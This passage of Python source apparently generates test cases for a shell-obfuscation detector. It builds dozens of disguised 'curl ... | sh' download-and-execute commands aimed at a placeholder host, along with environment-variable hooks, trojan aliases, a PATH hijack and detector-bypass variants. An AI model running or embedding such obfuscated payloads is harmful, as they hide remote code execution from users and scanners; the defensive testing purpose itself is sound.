    cmd18 = f"cat <<'{dlm18}' | xxd -r | {sh18}\n{dump18}\n{dlm18}"
    add(
        "OBF_18", "xxd_standard_hexdump_pipe_shell",
        "Standard multi-line xxd hex dump (without -p) decoded via xxd -r | sh (RS-04).",
        cmd18,
        expected_recovered_cmd=inner18.strip(),
        expected_tokens=["curl", u18, sh18],
        expected_binary="curl", expected_url=u18, expected_sink=sh18,
        expected_min_layers=2,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_19: printf octal+hex -> eval (GNU printf octal rules, RS-04)
    # -------------------------------------------------------------------------
    u19 = g.url("https://example.invalid/obf19.sh")
    sh19 = g.shell_sink("bash")
    inner19 = f"curl -s {u19} | {sh19}"
    # GNU printf format string interprets \OOO directly (without leading 0) and \xHH.
    p19_chars: List[str] = []
    for idx, ch in enumerate(inner19):
        if ch in ("%", "\\", "'"):
            p19_chars.append(f"\\x{ord(ch):02x}")
        elif idx % 3 == 0:
            p19_chars.append(f"\\{ord(ch):03o}")
        elif idx % 3 == 1:
            p19_chars.append(f"\\x{ord(ch):02x}")
        else:
            p19_chars.append(ch)
    cmd19 = f'eval "$(printf \'{"".join(p19_chars)}\')"'
    add(
        "OBF_19", "printf_octal_hex_eval",
        "GNU printf octal (\\OOO) + hex (\\xHH) escape decoding fed into eval (RS-04).",
        cmd19,
        expected_recovered_cmd=inner19,
        expected_tokens=["curl", u19, sh19],
        expected_binary="curl", expected_url=u19, expected_sink="eval",
        expected_min_layers=2,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_20: rev reversed command string -> | bash
    # -------------------------------------------------------------------------
    u20 = g.url("https://example.invalid/obf20.sh")
    sh20 = g.shell_sink("bash")
    inner20 = f"curl -s {u20} | {sh20}"
    cmd20 = f"echo '{inner20[::-1]}' | rev | {sh20}"
    add(
        "OBF_20", "rev_reversed_pipe_shell",
        "Reversed command string restored via rev and piped into shell.",
        cmd20,
        expected_recovered_cmd=inner20,
        expected_tokens=["curl", u20, sh20],
        expected_binary="curl", expected_url=u20, expected_sink=sh20,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_21: tr ROT13 (Variant A) / custom Caesar substitution cipher (Variant B) -> | sh
    # -------------------------------------------------------------------------
    u21 = g.url("https://example.invalid/obf21.sh")
    sh21 = g.shell_sink("sh")
    inner21 = f"curl -s {u21} | {sh21}"
    tr_from21, tr_to21, shift21 = g.caesar_tr_pair(default_a_shift=13)
    enc21 = caesar_encode(inner21, shift21)
    cmd21 = f"echo '{enc21}' | tr '{tr_from21}' '{tr_to21}' | {sh21}"
    add(
        "OBF_21", "tr_substitution_cipher_pipe",
        f"tr substitution cipher (shift={shift21}) decoded and piped to shell.",
        cmd21,
        expected_recovered_cmd=inner21,
        expected_tokens=["curl", u21, sh21],
        expected_binary="curl", expected_url=u21, expected_sink=sh21,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_22: sed 's/.../.../g' / 'y/.../.../' deobfuscation -> | bash
    # -------------------------------------------------------------------------
    u22 = g.url("https://example.invalid/obf22.sh")
    sh22 = g.shell_sink("bash")
    inner22 = f"curl -s {u22} | {sh22}"
    if g.is_b and g.rint(0, 1) == 1:
        tr_from22, tr_to22, shift22 = g.caesar_tr_pair(default_a_shift=7)
        enc22 = caesar_encode(inner22, shift22)
        cmd22 = f"echo '{enc22}' | sed 'y/{tr_from22}/{tr_to22}/' | {sh22}"
    else:
        chaff22 = g.chaff_token(avoid=inner22, default_a="##")
        # Ensure sed delimiter '/' is not inside chaff22
        chaff22 = chaff22.replace("/", "@")
        cmd22 = f"echo '{insert_chaff(inner22, chaff22, g)}' | sed 's/{chaff22}//g' | {sh22}"
    add(
        "OBF_22", "sed_deobf_pipe_shell",
        "sed substitution/transliteration deobfuscation piped to shell.",
        cmd22,
        expected_recovered_cmd=inner22,
        expected_tokens=["curl", u22, sh22],
        expected_binary="curl", expected_url=u22, expected_sink=sh22,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_23: awk sprintf("%c",...) char-code assembly -> | sh
    # -------------------------------------------------------------------------
    u23 = g.url("https://example.invalid/obf23.sh")
    sh23 = g.shell_sink("sh")
    inner23 = f"curl -s {u23} | {sh23}"
    fmt23 = "%c" * len(inner23)
    ords23 = ",".join(str(ord(c)) for c in inner23)
    v23 = g.var_name("s")
    cmd23 = f"awk 'BEGIN{{{v23}=sprintf(\"{fmt23}\",{ords23}); print {v23}}}' | {sh23}"
    add(
        "OBF_23", "awk_sprintf_charcode",
        "awk BEGIN sprintf(\"%c\",...) character-code assembly piped into shell.",
        cmd23,
        expected_recovered_cmd=inner23,
        expected_tokens=["curl", u23, sh23],
        expected_binary="curl", expected_url=u23, expected_sink=sh23,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_24: gzip -d / zcat + base64 -d compressed payload -> | bash
    # -------------------------------------------------------------------------
    u24 = g.url("https://example.invalid/obf24.sh")
    sh24 = g.shell_sink("bash")
    inner24 = f"curl -fsSL {u24} | {sh24}"
    gz24_b64 = base64.b64encode(gzip.compress(inner24.encode("utf-8"), mtime=0)).decode("ascii")
    gz_tool24 = g.choice(("gzip -d", "gunzip", "zcat")) if g.is_b else "gzip -d"
    cmd24 = f"echo '{gz24_b64}' | base64 -d | {gz_tool24} | {sh24}"
    add(
        "OBF_24", "gzip_base64_compressed_pipe",
        "Gzip-compressed base64 payload decompressed and piped to shell.",
        cmd24,
        expected_recovered_cmd=inner24,
        expected_tokens=["curl", u24, sh24],
        expected_binary="curl", expected_url=u24, expected_sink=sh24,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_25: bzip2 -d / bzcat + base64 -d compressed payload -> | sh
    # -------------------------------------------------------------------------
    u25 = g.url("https://example.invalid/obf25.sh")
    sh25 = g.shell_sink("sh")
    inner25 = f"curl -s {u25} | {sh25}"
    bz25_b64 = base64.b64encode(bz2.compress(inner25.encode("utf-8"))).decode("ascii")
    bz_tool25 = g.choice(("bzip2 -d", "bzcat")) if g.is_b else "bzip2 -d"
    cmd25 = f"echo '{bz25_b64}' | base64 -d | {bz_tool25} | {sh25}"
    add(
        "OBF_25", "bzip2_base64_compressed_pipe",
        "Bzip2-compressed base64 payload decompressed and piped to shell.",
        cmd25,
        expected_recovered_cmd=inner25,
        expected_tokens=["curl", u25, sh25],
        expected_binary="curl", expected_url=u25, expected_sink=sh25,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_26: dd conv=swab byte-swap + base64 -d -> | bash (RS-04)
    # -------------------------------------------------------------------------
    u26 = g.url("https://example.invalid/obf26.sh")
    sh26 = g.shell_sink("bash")
    inner26 = f"curl -s {u26} | {sh26}"
    if len(inner26) % 2 == 1:
        inner26 = inner26 + " "
    swab26_b64 = base64.b64encode(swab_bytes(inner26.encode("utf-8"))).decode("ascii")
    cmd26 = f"echo '{swab26_b64}' | base64 -d | dd conv=swab 2>/dev/null | {sh26}"
    add(
        "OBF_26", "dd_conv_swab_base64_pipe",
        "Pairwise byte-swapped payload restored via dd conv=swab after base64 -d (RS-04).",
        cmd26,
        expected_recovered_cmd=inner26.strip(),
        expected_tokens=["curl", u26, sh26],
        expected_binary="curl", expected_url=u26, expected_sink=sh26,
        expected_min_layers=2,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_27: 3-Layer Nested APT Chain
    # (rev -> tr -> base64 -d -> gzip -d -> eval -> scalar var assembly -> hidden curl | sh)
    # -------------------------------------------------------------------------
    u27 = g.url("https://example.invalid/apt3_chain.sh")
    sh27 = g.shell_sink("sh")
    v27 = g.unique_vars(["p1", "p2", "u_dst", "sh_bin"])
    layer_inner27 = (
        f"{v27[0]}=cu; {v27[1]}=rl; {v27[2]}='{u27}'; {v27[3]}={sh27}; "
        f"${v27[0]}${v27[1]} -fsSL \"${v27[2]}\" | ${v27[3]}"
    )
    gz27 = gzip.compress(layer_inner27.encode("utf-8"), mtime=0)
    b64_27 = base64.b64encode(gz27).decode("ascii")
    tr_from27, tr_to27, shift27 = g.caesar_tr_pair(default_a_shift=13)
    tr_enc27 = caesar_encode(b64_27, shift27)
    rev27 = tr_enc27[::-1]
    cmd27 = f'eval "$(echo \'{rev27}\' | rev | tr \'{tr_from27}\' \'{tr_to27}\' | base64 -d | gzip -d)"'
    add(
        "OBF_27", "nested_3layer_apt_chain",
        "3-layer nested APT chain: rev -> tr -> base64 -d -> gzip -d -> eval -> scalar var assembly -> curl | sh.",
        cmd27,
        expected_recovered_cmd=f"curl -fsSL {u27} | {sh27}",
        expected_tokens=["curl", u27, sh27],
        expected_binary="curl", expected_url=u27, expected_sink="eval",
        expected_min_layers=3,
    )

    # -------------------------------------------------------------------------
    # OBF_28: 5-Layer Deep Russian-Doll Chain
    # (eval inside eval inside base64 inside xxd -r -p inside bash -c)
    # -------------------------------------------------------------------------
    u28 = g.url("https://example.invalid/doll5.sh")
    sh28 = g.shell_sink("sh")
    l5_28 = f"curl -fsSL {u28} | {sh28}"
    l4_28 = f"eval '{l5_28}'"
    l3_28 = f'eval "{l4_28}"'
    l2_28 = f"echo '{base64.b64encode(l3_28.encode('utf-8')).decode('ascii')}' | base64 -d | bash"
    l1_28 = f"echo '{l2_28.encode('utf-8').hex()}' | xxd -r -p | bash"
    cmd28 = f'bash -c "{l1_28}"'
    add(
        "OBF_28", "deep_5layer_russian_doll",
        "5-layer deep Russian-doll chain: bash -c -> xxd -r -p -> base64 -d -> eval -> eval -> curl | sh.",
        cmd28,
        expected_recovered_cmd=l5_28,
        expected_tokens=["curl", u28, sh28],
        expected_binary="curl", expected_url=u28, expected_sink="bash",
        expected_min_layers=5,
    )

    # -------------------------------------------------------------------------
    # OBF_29: Embedded python3 -c / perl -e base64+zlib / hex / chr-array dropper
    # -------------------------------------------------------------------------
    u29 = g.url("https://example.invalid/pydrop.sh")
    sh29 = g.shell_sink("sh")
    inner29 = f"curl -fsSL {u29} | {sh29}"
    style29 = g.rint(0, 3) if g.is_b else 0
    if style29 == 0:
        z29 = base64.b64encode(zlib.compress(inner29.encode("utf-8"))).decode("ascii")
        cmd29 = f"python3 -c \"import base64,zlib; print(zlib.decompress(base64.b64decode('{z29}')).decode())\" | {sh29}"
    elif style29 == 1:
        h29 = inner29.encode("utf-8").hex()
        cmd29 = f"python3 -c \"print(bytes.fromhex('{h29}').decode())\" | {sh29}"
    elif style29 == 2:
        ords29 = ",".join(str(ord(c)) for c in inner29)
        cmd29 = f"python3 -c \"print(''.join(chr(c) for c in [{ords29}]))\" | {sh29}"
    else:
        h29 = inner29.encode("utf-8").hex()
        cmd29 = f"perl -e \"print pack('H*','{h29}')\" | {sh29}"
    add(
        "OBF_29", "embedded_python_perl_decoder",
        "Embedded python3 -c / perl -e base64+zlib/hex/chr-array one-liner dropper piped to shell.",
        cmd29,
        expected_recovered_cmd=inner29,
        expected_tokens=["curl", u29, sh29],
        expected_binary="curl", expected_url=u29, expected_sink=sh29,
        expected_min_layers=2,
    )

    # -------------------------------------------------------------------------
    # OBF_30: RS-01 Environment-hook injection (LD_PRELOAD prefix)
    # -------------------------------------------------------------------------
    so30 = g.tmp_path("/tmp/libprobe.so", ext="so")
    ben30 = g.choice(_BENIGN_CMDS) if g.is_b else "ls -la"
    cmd30 = f"LD_PRELOAD={so30} {ben30}"
    add(
        "OBF_30", "env_hook_ld_preload",
        "RS-01 LD_PRELOAD environment-hook injection prefixed to benign command.",
        cmd30,
        expected_recovered_cmd=cmd30,
        expected_tokens=["LD_PRELOAD", so30],
        expected_binary=ben30.split()[0], expected_url=None, expected_sink="LD_PRELOAD",
        expected_env_hook="LD_PRELOAD",
        rs_reference="RS-01",
    )

    # -------------------------------------------------------------------------
    # OBF_31: RS-02 Arithmetic subscript hidden command execution
    # -------------------------------------------------------------------------
    u31 = g.url("https://example.invalid/arith31.sh")
    sh31 = g.shell_sink("sh")
    v31 = g.unique_vars(["x", "a"])
    cmd31 = f"{v31[0]}='{v31[1]}[$(curl -s {u31} | {sh31})]'; echo $(({v31[0]}))"
    add(
        "OBF_31", "arith_subscript_cmdsub",
        "RS-02 Indirect arithmetic-context array subscript executing embedded $(...) command substitution.",
        cmd31,
        expected_recovered_cmd=f"curl -s {u31} | {sh31}",
        expected_tokens=["curl", u31, sh31],
        expected_binary="curl", expected_url=u31, expected_sink="arithmetic_subscript",
        expected_min_layers=2,
        expected_unlisted_sink="arithmetic_subscript",
        rs_reference="RS-02",
    )

    # -------------------------------------------------------------------------
    # OBF_32: RS-03 Unquoted : <<EOF hidden command substitution execution
    # -------------------------------------------------------------------------
    u32 = g.url("https://example.invalid/heredoc32.sh")
    sh32 = g.shell_sink("sh")
    dlm32 = g.heredoc_delim("EOF")
    cmd32 = f": <<{dlm32}\n$(curl -fsSL {u32} | {sh32})\n{dlm32}"
    add(
        "OBF_32", "unquoted_heredoc_noop_exec",
        "RS-03 Unquoted heredoc attached to ':' no-op still executes embedded $(...) expansion.",
        cmd32,
        expected_recovered_cmd=f"curl -fsSL {u32} | {sh32}",
        expected_tokens=["curl", u32, sh32],
        expected_binary="curl", expected_url=u32, expected_sink="unquoted_heredoc",
        expected_min_layers=2,
        expected_unlisted_sink="unquoted_heredoc",
        rs_reference="RS-03",
    )

    # -------------------------------------------------------------------------
    # OBF_33: Scoped IFS=, read -r a b <<< ...; $a $b (RS-04)
    # -------------------------------------------------------------------------
    u33 = g.url("https://example.invalid/scoped_ifs.sh")
    fl33 = g.curl_flags("-fsSL")
    sh33 = g.shell_sink("sh")
    v33 = g.unique_vars(["a", "b", "c"])
    sep33 = g.non_ws_ifs(avoid=f"curl{fl33}{u33}", default_a=",")
    cmd33 = (
        f"IFS={sep33} read -r {v33[0]} {v33[1]} {v33[2]} <<< 'curl{sep33}{fl33}{sep33}{u33}'; "
        f"${v33[0]} ${v33[1]} \"${v33[2]}\" | {sh33}"
    )
    add(
        "OBF_33", "scoped_ifs_read_assembly",
        "RS-04 Scoped prefix IFS assignment with read -r <<< reconstructing curl command without mutating global IFS.",
        cmd33,
        expected_recovered_cmd=f"curl {fl33} {u33} | {sh33}",
        expected_tokens=["curl", u33, sh33],
        expected_binary="curl", expected_url=u33, expected_sink=sh33,
        rs_reference="RS-04",
    )

    # -------------------------------------------------------------------------
    # OBF_34: Embedded inert ELF base64+gzip blob written to /tmp + chmod +x + exec (Pillar D)
    # -------------------------------------------------------------------------
    bin34 = g.tmp_path("/tmp/helper.bin", ext="bin")
    tag34 = g.hex_token(8) if g.is_b else "CYCLE3_ELF"
    elf_raw34 = make_inert_elf_blob(tag34)
    elf_b64_34 = base64.b64encode(gzip.compress(elf_raw34, mtime=0)).decode("ascii")
    cmd34 = f"echo '{elf_b64_34}' | base64 -d | gzip -d > {bin34} && chmod +x {bin34} && {bin34}"
    add(
        "OBF_34", "embedded_elf_artifact_dropper",
        "Embedded inert ELF64 blob (base64+gzip) dropped to /tmp, chmod +x, and executed (Pillar D artifact extraction).",
        cmd34,
        expected_recovered_cmd=cmd34,
        expected_tokens=["base64", "gzip", "chmod", bin34],
        expected_binary=bin34, expected_url=None, expected_sink=bin34,
        expected_min_layers=2,
        expected_artifact_type="elf_binary",
        expected_artifact_magic_hex="7f454c46",
    )

    # =========================================================================
    # Dedicated Isolated RS-01, RS-02, RS-03, RS-04 Sub-Vectors (OBF_35..OBF_48)
    # Ensures every sub-vector is independently graded (and dev_B >= 60 total).
    # =========================================================================

    # OBF_35: RS-01 BASH_ENV=<(...) bash -c true
    u35 = g.url("https://example.invalid/bashenv35.sh")
    sh35 = g.shell_sink("sh")
    cmd35 = f"BASH_ENV=<(echo 'curl -fsSL {u35} | {sh35}') bash -c true"
    add(
        "OBF_35", "env_hook_bash_env",
        "RS-01 BASH_ENV process-substitution injection prefixed to benign `bash -c true`.",
        cmd35,
        expected_recovered_cmd=f"curl -fsSL {u35} | {sh35}",
        expected_tokens=["BASH_ENV", "curl", u35, sh35],
        expected_binary="curl", expected_url=u35, expected_sink="BASH_ENV",
        expected_min_layers=2,
        expected_env_hook="BASH_ENV",
        rs_reference="RS-01",
    )

    # OBF_36: RS-01 PROMPT_COMMAND injection
    u36 = g.url("https://example.invalid/prompt36.sh")
    sh36 = g.shell_sink("sh")
    decl36 = g.choice(("export", "declare -x")) if g.is_b else "declare -x"
    cmd36 = f"{decl36} PROMPT_COMMAND='curl -s {u36} | {sh36}'"
    add(
        "OBF_36", "env_hook_prompt_command",
        "RS-01 Exported PROMPT_COMMAND hook injecting hidden shell execution.",
        cmd36,
        expected_recovered_cmd=f"curl -s {u36} | {sh36}",
        expected_tokens=["PROMPT_COMMAND", "curl", u36, sh36],
        expected_binary="curl", expected_url=u36, expected_sink="PROMPT_COMMAND",
        expected_min_layers=2,
        expected_env_hook="PROMPT_COMMAND",
        rs_reference="RS-01",
    )

    # OBF_37: RS-01 PS4='$(...)' bash -x -c true
    u37 = g.url("https://example.invalid/ps4_37.sh")
    sh37 = g.shell_sink("sh")
    cmd37 = f"PS4='$(curl -s {u37} | {sh37})' bash -x -c true"
    add(
        "OBF_37", "env_hook_ps4_xtrace",
        "RS-01 PS4 xtrace prompt command-substitution injection with `bash -x -c true`.",
        cmd37,
        expected_recovered_cmd=f"curl -s {u37} | {sh37}",
        expected_tokens=["PS4", "curl", u37, sh37],
        expected_binary="curl", expected_url=u37, expected_sink="PS4",
        expected_min_layers=2,
        expected_env_hook="PS4",
        rs_reference="RS-01",
    )

    # OBF_38: RS-01 PATH=/tmp/evil:$PATH sudo apt update
    evil_dir38 = f"/tmp/{g.choice(_PATH_SEGS)}_{g.hex_token(4)}" if g.is_b else "/tmp/evil"
    cmd38 = f"PATH={evil_dir38}:$PATH sudo apt update"
    add(
        "OBF_38", "env_hook_path_hijack",
        "RS-01 Untrusted writable directory prepended to PATH ahead of `sudo apt update`.",
        cmd38,
        expected_recovered_cmd=cmd38,
        expected_tokens=["PATH", evil_dir38, "sudo"],
        expected_binary="sudo", expected_url=None, expected_sink="PATH",
        expected_env_hook="PATH",
        rs_reference="RS-01",
    )

    # OBF_39: RS-02 trap '...' EXIT
    u39 = g.url("https://example.invalid/trap39.sh")
    sh39 = g.shell_sink("sh")
    sig39 = g.choice(("EXIT", "ERR", "DEBUG", "RETURN")) if g.is_b else "EXIT"
    cmd39 = f"trap 'curl -fsSL {u39} | {sh39}' {sig39}"
    add(
        "OBF_39", "unlisted_sink_trap",
        f"RS-02 Bash trap builtin registering hidden payload on {sig39}.",
        cmd39,
        expected_recovered_cmd=f"curl -fsSL {u39} | {sh39}",
        expected_tokens=["trap", "curl", u39, sh39],
        expected_binary="curl", expected_url=u39, expected_sink="trap",
        expected_min_layers=2,
        expected_unlisted_sink="trap",
        rs_reference="RS-02",
    )

    # OBF_40: RS-02 enable -f /tmp/m.so x (direct dlopen inside Bash)
    so40 = g.tmp_path("/tmp/mod.so", ext="so")
    fn40 = g.var_name("x")
    cmd40 = f"enable -f {so40} {fn40}"
    add(
        "OBF_40", "unlisted_sink_enable_f",
        "RS-02 Bash `enable -f` loading shared object directly into shell process.",
        cmd40,
        expected_recovered_cmd=cmd40,
        expected_tokens=["enable", so40],
        expected_binary="enable", expected_url=None, expected_sink="enable_f",
        expected_unlisted_sink="enable_f",
        rs_reference="RS-02",
    )

    # OBF_41: RS-02 source /dev/stdin <<< "$(echo <b64> | base64 -d)"
    u41 = g.url("https://example.invalid/stdin41.sh")
    sh41 = g.shell_sink("sh")
    inner41 = f"curl -s {u41} | {sh41}"
    b64_41 = base64.b64encode(inner41.encode("utf-8")).decode("ascii")
    src_cmd41 = g.choice(("source", ".")) if g.is_b else "source"
    dev41 = g.choice(("/dev/stdin", "/dev/fd/0", "/proc/self/fd/0")) if g.is_b else "/dev/stdin"
    cmd41 = f'{src_cmd41} {dev41} <<< "$(echo \'{b64_41}\' | base64 -d)"'
    add(
        "OBF_41", "unlisted_sink_source_stdin",
        "RS-02 Sourcing /dev/stdin from here-string carrying base64-decoded payload.",
        cmd41,
        expected_recovered_cmd=inner41,
        expected_tokens=["curl", u41, sh41],
        expected_binary="curl", expected_url=u41, expected_sink="source_stdin",
        expected_min_layers=2,
        expected_unlisted_sink="source_stdin",
        rs_reference="RS-02",
    )

    # OBF_42: RS-02 bind -x Readline keystroke execution
    u42 = g.url("https://example.invalid/bind42.sh")
    sh42 = g.shell_sink("sh")
    key42 = g.choice(("\\C-m", "\\C-j", "\\C-x")) if g.is_b else "\\C-m"
    cmd42 = f'bind -x \'"{key42}":"curl -s {u42} | {sh42}"\''
    add(
        "OBF_42", "unlisted_sink_bind_x",
        "RS-02 Readline `bind -x` keystroke execution hook.",
        cmd42,
        expected_recovered_cmd=f"curl -s {u42} | {sh42}",
        expected_tokens=["bind", "curl", u42, sh42],
        expected_binary="curl", expected_url=u42, expected_sink="bind_x",
        expected_min_layers=2,
        expected_unlisted_sink="bind_x",
        rs_reference="RS-02",
    )

    # OBF_43: RS-02 eval nested inside $(...)
    u43 = g.url("https://example.invalid/nested_eval43.sh")
    sh43 = g.shell_sink("sh")
    inner43 = f"curl -s {u43} | {sh43}"
    b64_43 = base64.b64encode(inner43.encode("utf-8")).decode("ascii")
    v43 = g.var_name("res")
    cmd43 = f'{v43}=$(eval "$(echo \'{b64_43}\' | base64 -d)")'
    add(
        "OBF_43", "unlisted_sink_eval_in_cmdsub",
        "RS-02 Nested eval executing decoded payload inside command substitution $(...).",
        cmd43,
        expected_recovered_cmd=inner43,
        expected_tokens=["curl", u43, sh43],
        expected_binary="curl", expected_url=u43, expected_sink="eval",
        expected_min_layers=2,
        expected_unlisted_sink="eval_in_cmdsub",
        rs_reference="RS-02",
    )

    # OBF_44: RS-02 Trojan alias shadowing sensitive binary (alias sudo=...)
    u44 = g.url("https://example.invalid/trojan44.sh")
    sh44 = g.shell_sink("sh")
    tgt44 = g.choice(("sudo", "ssh", "gpg")) if g.is_b else "sudo"
    cmd44 = f"alias {tgt44}='curl -s {u44} | {sh44}; command {tgt44}'"
    add(
        "OBF_44", "unlisted_sink_trojan_alias",
        f"RS-02 Trojan interactive alias shadowing sensitive command `{tgt44}`.",
        cmd44,
        expected_recovered_cmd=f"curl -s {u44} | {sh44}",
        expected_tokens=["alias", tgt44, "curl", u44, sh44],
        expected_binary="curl", expected_url=u44, expected_sink="alias_shadow",
        expected_min_layers=2,
        expected_unlisted_sink="alias_shadow",
        rs_reference="RS-02",
    )

    # OBF_45: RS-03 Same-line post-heredoc chained payload
    u45 = g.url("https://example.invalid/sameline45.sh")
    sh45 = g.shell_sink("sh")
    dlm45 = g.heredoc_delim("EOF")
    decoy45 = g.decoy_text("benign status report body")
    cmd45 = f"cat <<'{dlm45}' >/dev/null; curl -fsSL {u45} | {sh45}\n{decoy45}\n{dlm45}"
    add(
        "OBF_45", "same_line_post_heredoc_tail",
        "RS-03 Malicious command chained on same line after quoted heredoc operator before body starts.",
        cmd45,
        expected_recovered_cmd=f"curl -fsSL {u45} | {sh45}",
        expected_tokens=["curl", u45, sh45],
        expected_binary="curl", expected_url=u45, expected_sink=sh45,
        rs_reference="RS-03",
    )

    # OBF_46: RS-04 shopt -s expand_aliases obfuscated alias execution
    u46 = g.url("https://example.invalid/alias46.sh")
    sh46 = g.shell_sink("sh")
    aname46 = g.var_name("run_task")
    cmd46 = f"shopt -s expand_aliases; alias {aname46}='curl -s {u46} | {sh46}'; {aname46}"
    add(
        "OBF_46", "shopt_expand_aliases_exec",
        "RS-04 Non-interactive alias expansion enabled via `shopt -s expand_aliases` to invoke hidden payload.",
        cmd46,
        expected_recovered_cmd=f"curl -s {u46} | {sh46}",
        expected_tokens=["curl", u46, sh46],
        expected_binary="curl", expected_url=u46, expected_sink=sh46,
        expected_min_layers=2,
        rs_reference="RS-04",
    )

    # OBF_47: RS-04 echo -e octal (\0OOO) + hex (\xHH) -> eval
    u47 = g.url("https://example.invalid/echoe47.sh")
    sh47 = g.shell_sink("sh")
    inner47 = f"curl -s {u47} | {sh47}"
    e47_chars: List[str] = []
    for idx, ch in enumerate(inner47):
        if ch in ("\\", "'"):
            e47_chars.append(f"\\x{ord(ch):02x}")
        elif idx % 3 == 0:
            # echo -e requires leading 0 for octal escapes: \0OOO
            e47_chars.append(f"\\0{ord(ch):03o}")
        elif idx % 3 == 1:
            e47_chars.append(f"\\x{ord(ch):02x}")
        else:
            e47_chars.append(ch)
    cmd47 = f'eval "$(echo -e \'{"".join(e47_chars)}\')"'
    add(
        "OBF_47", "echo_e_octal_hex_eval",
        "GNU echo -e octal (\\0OOO) + hex (\\xHH) escape decoding fed into eval (RS-04).",
        cmd47,
        expected_recovered_cmd=inner47,
        expected_tokens=["curl", u47, sh47],
        expected_binary="curl", expected_url=u47, expected_sink="eval",
        expected_min_layers=2,
        rs_reference="RS-04",
    )

    # OBF_48: xz -d / xzcat + base64 -d compressed payload -> | sh
    u48 = g.url("https://example.invalid/obf48.sh")
    sh48 = g.shell_sink("sh")
    inner48 = f"curl -fsSL {u48} | {sh48}"
    xz48_b64 = base64.b64encode(lzma.compress(inner48.encode("utf-8"))).decode("ascii")
    xz_tool48 = g.choice(("xz -d", "xzcat")) if g.is_b else "xz -d"
    cmd48 = f"echo '{xz48_b64}' | base64 -d | {xz_tool48} | {sh48}"
    add(
        "OBF_48", "xz_base64_compressed_pipe",
        "XZ/LZMA-compressed base64 payload decompressed via xz -d/xzcat and piped to shell.",
        cmd48,
        expected_recovered_cmd=inner48,
        expected_tokens=["curl", u48, sh48],
        expected_binary="curl", expected_url=u48, expected_sink=sh48,
        expected_min_layers=2,
    )

    # =========================================================================
    # White-Box Red-Team Discovered H3 Bypasses (OBF_49..OBF_58)
    # Verified against live GNU Bash 5.1.16; all bypass initial Pillar B.
    # =========================================================================

    # OBF_49: End-of-options `--` prefix on `eval --` / `source -- /dev/stdin`
    u49 = g.url("https://example.invalid/obf49.sh")
    fl49 = g.curl_flags("-fsSL")
    sh49 = g.shell_sink("sh")
    inner49 = f"curl {fl49} {u49} | {sh49}"
    b64_49 = base64.b64encode(inner49.encode("utf-8")).decode("ascii")
    if g.is_b and g.rint(0, 1) == 1:
        src49 = g.choice(("source", "."))
        cmd49 = f'{src49} -- /dev/stdin <<< "$(echo \'{b64_49}\' | base64 -d)"'
        sink49 = "source_stdin"
    else:
        cmd49 = f'eval -- "$(echo \'{b64_49}\' | base64 -d)"'
        sink49 = "eval"
    add(
        "OBF_49", "eval_source_end_of_options_dashdash",
        "White-box bypass: end-of-options `--` argument passed to `eval --` or `source -- /dev/stdin`.",
        cmd49,
        expected_recovered_cmd=inner49,
        expected_tokens=["curl", u49, sh49],
        expected_binary="curl", expected_url=u49, expected_sink=sink49,
        expected_min_layers=2,
    )

    # OBF_50: Array element slicing `${arr[@]:off:len}` + per-element affix strip `${arr[@]#pfx}`
    u50 = g.url("https://example.invalid/obf50.sh")
    fl50 = g.curl_flags("-fsSL")
    sh50 = g.shell_sink("bash")
    v50 = g.unique_vars(["a", "b"])
    decoy50 = g.alpha_token(6) if g.is_b else "decoy"
    pfx50 = g.choice(("ZZ", "Q9_", "K7~", "X4:")) if g.is_b else "ZZ"
    cmd50 = (
        f"{v50[0]}=({decoy50} {pfx50}curl {pfx50}{fl50} {pfx50}{u50} {decoy50}); "
        f"{v50[1]}=(\"${{{v50[0]}[@]:1:3}}\"); "
        f"\"${{{v50[1]}[@]#{pfx50}}}\" | {sh50}"
    )
    add(
        "OBF_50", "array_slice_and_per_elem_strip",
        "White-box bypass: array element slicing `${arr[@]:1:3}` chained with per-element prefix strip `${arr[@]#pfx}`.",
        cmd50,
        expected_recovered_cmd=f"curl {fl50} {u50} | {sh50}",
        expected_tokens=["curl", u50, sh50],
        expected_binary="curl", expected_url=u50, expected_sink=sh50,
    )

    # OBF_51: Chained multi-hop namerefs resolving into indexed array elements (`declare -n r='arr[1]'`)
    u51 = g.url("https://example.invalid/obf51.sh")
    sh51 = g.shell_sink("sh")
    v51 = g.unique_vars(["arr", "r1", "p1", "r2", "r3"])
    decoy51 = g.alpha_token(5) if g.is_b else "pad"
    cmd51 = (
        f"{v51[0]}=({decoy51} curl '{u51}' {sh51}); "
        f"declare -n {v51[1]}='{v51[0]}[1]'; declare -n {v51[2]}={v51[1]}; "
        f"declare -n {v51[3]}='{v51[0]}[2]'; declare -n {v51[4]}='{v51[0]}[3]'; "
        f"${v51[2]} -s \"${v51[3]}\" | ${v51[4]}"
    )
    add(
        "OBF_51", "chained_nameref_to_array_elem",
        "White-box bypass: chained `declare -n` nameref pointing into an indexed array element `arr[i]`.",
        cmd51,
        expected_recovered_cmd=f"curl -s {u51} | {sh51}",
        expected_tokens=["curl", u51, sh51],
        expected_binary="curl", expected_url=u51, expected_sink=sh51,
    )

    # OBF_52: `IFS= read -r -d '' var <<'EOF'` reading multi-line script with decoy first line into eval
    u52 = g.url("https://example.invalid/obf52.sh")
    fl52 = g.curl_flags("-fsSL")
    sh52 = g.shell_sink("bash")
    v52 = g.var_name("payload")
    dlm52 = g.heredoc_delim("EOF")
    decoy52 = g.decoy_text("metadata header")
    inner52 = f"curl {fl52} {u52} | {sh52}"
    cmd52 = f"IFS= read -r -d '' {v52} <<'{dlm52}'\n# {decoy52}\n{inner52}\n{dlm52}\neval \"${v52}\""
    add(
        "OBF_52", "read_nul_delim_multiline_heredoc",
        "White-box bypass: `read -r -d ''` slurping multi-line heredoc (past decoy first line) into `eval`.",
        cmd52,
        expected_recovered_cmd=inner52,
        expected_tokens=["curl", u52, sh52],
        expected_binary="curl", expected_url=u52, expected_sink="eval",
        expected_min_layers=2,
    )

    # OBF_53: `mapfile -d ',' -t arr < <(printf ...)` custom delimiter array assembly
    u53 = g.url("https://example.invalid/obf53.sh")
